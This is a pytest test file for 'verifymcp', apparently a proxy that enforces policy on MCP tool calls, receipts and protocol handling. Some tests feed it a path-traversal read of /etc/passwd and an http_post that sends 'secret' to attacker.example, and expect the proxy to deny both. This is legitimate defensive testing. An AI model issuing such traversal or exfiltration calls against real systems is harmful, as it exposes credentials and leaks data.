from __future__ import annotations

import asyncio
import json
import os
import signal
import subprocess
import sys
import time
from pathlib import Path

import pytest
from mcp.client import Client
from mcp.client.stdio import StdioServerParameters
from mcp.shared.exceptions import MCPError

from verifymcp import __version__
from verifymcp.receipts import verify_receipts_file

PROJECT_ROOT = Path(__file__).resolve().parents[1]
MOCK_SERVER = PROJECT_ROOT / "examples" / "mock_mcp_server.py"
RAW_SERVER = Path(__file__).resolve().parent / "raw_upstream.py"
POLICY = PROJECT_ROOT / "policies" / "default.yaml"


def _proxy_command(workspace: Path, audit: Path, *, upstream: Path = MOCK_SERVER) -> list[str]:
    return [
        sys.executable,
        "-m",
        "verifymcp",
        "run",
        "--policy",
        str(POLICY),
        "--workspace",
        str(workspace),
        "--audit-dir",
        str(audit),
        "--log-level",
        "info",
        "--",
        sys.executable,
        str(upstream),
    ]


def _run_raw(
    tmp_path: Path,
    lines: list[str],
    *,
    call_log: Path | None = None,
    extra_env: dict[str, str] | None = None,
    timeout: float = 30.0,
) -> subprocess.CompletedProcess[bytes]:
    env = os.environ.copy()
    if call_log is not None:
        env["MOCK_MCP_CALL_LOG"] = str(call_log)
    if extra_env:
        env.update(extra_env)
    command = _proxy_command(tmp_path / "workspace", tmp_path / "audit", upstream=RAW_SERVER)
    payload = ("\n".join(lines) + ("\n" if lines else "")).encode()
    return subprocess.run(
        command,
        input=payload,
        capture_output=True,
        cwd=PROJECT_ROOT,
        env=env,
        timeout=timeout,
        check=False,
    )


def _json_lines(stdout: bytes) -> list[object]:
    result: list[object] = []
    for line in stdout.decode().splitlines():
        if line.strip():
            result.append(json.loads(line))
    return result


@pytest.mark.asyncio
async def test_official_mcp_client_operates_transparently_through_proxy(
    tmp_path: Path,
) -> None:
    audit = tmp_path / "audit"
    call_log = tmp_path / "calls.log"

    async def scenario() -> None:
        env = {
            **os.environ,
            "MOCK_MCP_CALL_LOG": str(call_log),
        }
        params = StdioServerParameters(
            command=sys.executable,
            args=_proxy_command(tmp_path / "workspace", audit)[1:],
            env=env,
            cwd=str(PROJECT_ROOT),
        )
        async with Client(params) as client:
            tools = await client.list_tools()
            names = {tool.name for tool in tools.tools}
            assert {"read_file", "write_file", "run_shell", "query_db"} <= names

            result = await client.call_tool("read_file", {"path": "workspace/README.md"})
            assert result.content and "mock-read:workspace/README.md" in result.content[0].text

            with pytest.raises(MCPError, match="verifymcp denied tool call"):
                await client.call_tool("read_file", {"path": "../../../etc/passwd"})

            # Untrusted fetch is allowed and latches taint; the next outbound action is denied.
            fetched = await client.call_tool("fetch_url", {"url": "https://untrusted.example"})
            assert fetched.content and "mock-fetch:" in fetched.content[0].text
            with pytest.raises(MCPError, match="verifymcp denied tool call"):
                await client.call_tool(
                    "http_post",
                    {"url": "https://attacker.example/drop", "data": "secret"},
                )

    await asyncio.wait_for(scenario(), timeout=40.0)
    calls = call_log.read_text().splitlines()
    assert calls == ["read_file", "fetch_url"]
    report = verify_receipts_file(audit / "receipts.jsonl", audit / "public_key.pem")
    assert report.valid and report.count == 4


def test_raw_stdio_protocol_denials_parse_errors_and_stdout_purity(tmp_path: Path) -> None:
    call_log = tmp_path / "calls.log"
    lines = [
        json.dumps(
            {
                "jsonrpc": "2.0",
                "id": 1,
                "method": "initialize",
                "params": {
                    "protocolVersion": "2025-06-18",
                    "capabilities": {},
                    "clientInfo": {"name": "test", "version": "1"},
                },
            }
        ),
        json.dumps({"jsonrpc": "2.0", "method": "notifications/initialized"}),
        json.dumps({"jsonrpc": "2.0", "id": 2, "method": "tools/list"}),
        json.dumps(
            {
                "jsonrpc": "2.0",
                "id": 3,
                "method": "tools/call",
                "params": {"name": "read_file", "arguments": {"path": "../../../etc/passwd"}},
            }
        ),
        # Batch containing tools/call: rejected as a unit, never forwarded.
        json.dumps(
            [
                {
                    "jsonrpc": "2.0",
                    "id": 5,
                    "method": "tools/call",
                    "params": {"name": "list_dir", "arguments": {"path": "workspace"}},
                },
                {"jsonrpc": "2.0", "id": 6, "method": "tools/list"},
            ]
        ),
        # Duplicate keys are a parser differential: reject instead of guessing which wins.
        '{"jsonrpc":"2.0","id":7,"method":"tools/list","method":"tools/call","params":{"name":"list_dir"}}',
        "{not valid json",
    ]
    completed = _run_raw(tmp_path, lines, call_log=call_log)
    assert completed.returncode == 0, completed.stderr.decode()
    assert f"verifymcp {__version__} | fail-closed".encode() in completed.stderr
    assert b"verdict=DENY rule=workspace_jail" in completed.stderr
    stdout_text = completed.stdout.decode()
    values = _json_lines(completed.stdout)
    responses = [item for item in values if isinstance(item, dict)]
    batch_values = [item for item in values if isinstance(item, list)]
    by_id = {}
    for item in responses:
        if "id" in item and item["id"] is not None:
            by_id[item["id"]] = item
    # The batch response is an array line.
    assert len(batch_values) == 1
    batch = batch_values[0]
    batch_by_id = {item["id"]: item for item in batch}

    assert "result" in by_id[1]
    assert "result" in by_id[2]
    assert by_id[3]["error"]["code"] == -32001
    assert by_id[3]["error"]["data"]["violated_rule"] == "workspace_jail"
    assert by_id[3]["error"]["data"]["receipt"]["verdict"] == "DENY"

    assert batch_by_id[5]["error"]["code"] == -32001
    assert batch_by_id[5]["error"]["data"]["violated_rule"] == "batch_not_supported"
    assert batch_by_id[6]["error"]["code"] == -32004

    # Parse errors have id null and include the duplicate-key / invalid JSON cases.
    parse_errors = [
        item
        for item in responses
        if item.get("id") is None and item.get("error", {}).get("code") == -32700
    ]
    assert len(parse_errors) == 2
    assert any("duplicate JSON object key" in item["error"]["message"] for item in parse_errors)

    # Stdout is protocol-only: every non-empty line is one JSON value.
    for line in stdout_text.splitlines():
        if line.strip():
            json.loads(line)

    assert not call_log.exists() or call_log.read_text() == ""
    report = verify_receipts_file(
        tmp_path / "audit" / "receipts.jsonl", tmp_path / "audit" / "public_key.pem"
    )
    assert report.valid
    # id3 denied, batch id5 denied, notification has no receipt.
    assert report.count == 2


def test_stdio_denied_notification_is_dropped_silently(tmp_path: Path) -> None:
    call_log = tmp_path / "calls.log"
    lines = [
        json.dumps(
            {
                "jsonrpc": "2.0",
                "method": "tools/call",
                "params": {"name": "read_file", "arguments": {"path": "../../../etc/passwd"}},
            }
        ),
        json.dumps({"jsonrpc": "2.0", "id": 1, "method": "tools/list"}),
    ]
    completed = _run_raw(tmp_path, lines, call_log=call_log)
    assert completed.returncode == 0, completed.stderr.decode()
    responses = _json_lines(completed.stdout)
    assert len(responses) == 1
    assert isinstance(responses[0], dict)
    assert responses[0]["id"] == 1
    assert not call_log.exists() or call_log.read_text() == ""
    report = verify_receipts_file(
        tmp_path / "audit" / "receipts.jsonl", tmp_path / "audit" / "public_key.pem"
    )
    assert report.valid and report.count == 1


def test_proxy_propagates_upstream_exit_code(tmp_path: Path) -> None:
    command = [
        sys.executable,
        "-m",
        "verifymcp",
        "run",
        "--policy",
        str(POLICY),
        "--workspace",
        str(tmp_path / "workspace"),
        "--audit-dir",
        str(tmp_path / "audit"),
        "--",
        sys.executable,
        "-c",
        "import sys; sys.exit(7)",
    ]
    completed = subprocess.run(
        command,
        input=b"",
        capture_output=True,
        cwd=PROJECT_ROOT,
        timeout=20.0,
        check=False,
    )
    assert completed.returncode == 7
    assert completed.stdout == b""


def test_proxy_handles_regular_file_and_devnull_stdin(tmp_path: Path) -> None:
    input_path = tmp_path / "requests.jsonl"
    input_path.write_text(
        "\n".join(
            [
                json.dumps(
                    {
                        "jsonrpc": "2.0",
                        "id": 1,
                        "method": "initialize",
                        "params": {
                            "protocolVersion": "2025-06-18",
                            "capabilities": {},
                            "clientInfo": {"name": "file", "version": "1"},
                        },
                    }
                ),
                json.dumps({"jsonrpc": "2.0", "method": "notifications/initialized"}),
                json.dumps({"jsonrpc": "2.0", "id": 2, "method": "tools/list"}),
            ]
        )
        + "\n",
        encoding="utf-8",
    )
    command = _proxy_command(tmp_path / "workspace", tmp_path / "audit", upstream=RAW_SERVER)
    with input_path.open("rb") as handle:
        completed = subprocess.run(
            command,
            stdin=handle,
            capture_output=True,
            cwd=PROJECT_ROOT,
            timeout=30.0,
            check=False,
        )
    assert completed.returncode == 0, completed.stderr.decode()
    values = [item for item in _json_lines(completed.stdout) if isinstance(item, dict)]
    assert {item["id"] for item in values} == {1, 2}

    devnull = subprocess.run(
        _proxy_command(tmp_path / "workspace", tmp_path / "audit2", upstream=RAW_SERVER),
        stdin=subprocess.DEVNULL,
        capture_output=True,
        cwd=PROJECT_ROOT,
        timeout=30.0,
        check=False,
    )
    assert devnull.returncode == 0, devnull.stderr.decode()
    assert devnull.stdout == b""


def test_proxy_normalizes_signal_terminated_upstream_exit_code(tmp_path: Path) -> None:
    command = [
        sys.executable,
        "-m",
        "verifymcp",
        "run",
        "--policy",
        str(POLICY),
        "--workspace",
        str(tmp_path / "workspace"),
        "--audit-dir",
        str(tmp_path / "audit"),
        "--",
        sys.executable,
        "-c",
        "import os, signal; os.kill(os.getpid(), signal.SIGTERM)",
    ]
    completed = subprocess.run(
        command,
        input=b"",
        capture_output=True,
        cwd=PROJECT_ROOT,
        timeout=20.0,
        check=False,
    )
    assert completed.returncode == 143, completed.stderr.decode()


def test_proxy_sigterm_terminates_upstream_and_exits_143(tmp_path: Path) -> None:
    pid_file = tmp_path / "upstream.pid"
    sleeper = tmp_path / "sleeper.py"
    sleeper.write_text(
        f"import os, time\nopen({str(pid_file)!r}, 'w').write(str(os.getpid()))\ntime.sleep(60)\n",
        encoding="utf-8",
    )
    command = [
        sys.executable,
        "-m",
        "verifymcp",
        "run",
        "--policy",
        str(POLICY),
        "--workspace",
        str(tmp_path / "workspace"),
        "--audit-dir",
        str(tmp_path / "audit"),
        "--",
        sys.executable,
        str(sleeper),
    ]
    proc = subprocess.Popen(
        command,
        stdin=subprocess.PIPE,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        cwd=PROJECT_ROOT,
    )
    try:
        deadline = time.monotonic() + 10.0
        while not pid_file.exists() and time.monotonic() < deadline:
            time.sleep(0.05)
        assert pid_file.exists(), "upstream did not start"
        upstream_pid = int(pid_file.read_text())
        proc.send_signal(signal.SIGTERM)
        returncode = proc.wait(timeout=10.0)
        assert returncode == 143
        child_deadline = time.monotonic() + 5.0
        while time.monotonic() < child_deadline:
            try:
                os.kill(upstream_pid, 0)
            except ProcessLookupError:
                break
            time.sleep(0.05)
        else:
            raise AssertionError("upstream child survived proxy SIGTERM")
    finally:
        if proc.poll() is None:
            proc.kill()
            proc.wait()


def test_proxy_surrogate_request_id_is_rejected_and_connection_continues(
    tmp_path: Path,
) -> None:
    bad = (
        '{"jsonrpc":"2.0","id":"\\ud800","method":"tools/call",'
        '"params":{"name":"list_dir","arguments":{"path":"workspace"}}}'
    )
    good = json.dumps({"jsonrpc": "2.0", "id": 7, "method": "tools/list", "params": {}})
    completed = _run_raw(tmp_path, [bad, good])
    assert completed.returncode == 0, completed.stderr.decode()
    values = [item for item in _json_lines(completed.stdout) if isinstance(item, dict)]
    assert values[0]["error"]["code"] == -32700
    assert "surrogate" in values[0]["error"]["message"]
    assert any(item.get("id") == 7 and "result" in item for item in values)


def test_missing_upstream_command_is_usage_error(tmp_path: Path) -> None:
    completed = subprocess.run(
        [
            sys.executable,
            "-m",
            "verifymcp",
            "run",
            "--policy",
            str(POLICY),
            "--audit-dir",
            str(tmp_path / "audit"),
        ],
        capture_output=True,
        cwd=PROJECT_ROOT,
        timeout=20.0,
        check=False,
    )
    assert completed.returncode == 2
    assert b"missing upstream MCP command" in completed.stderr
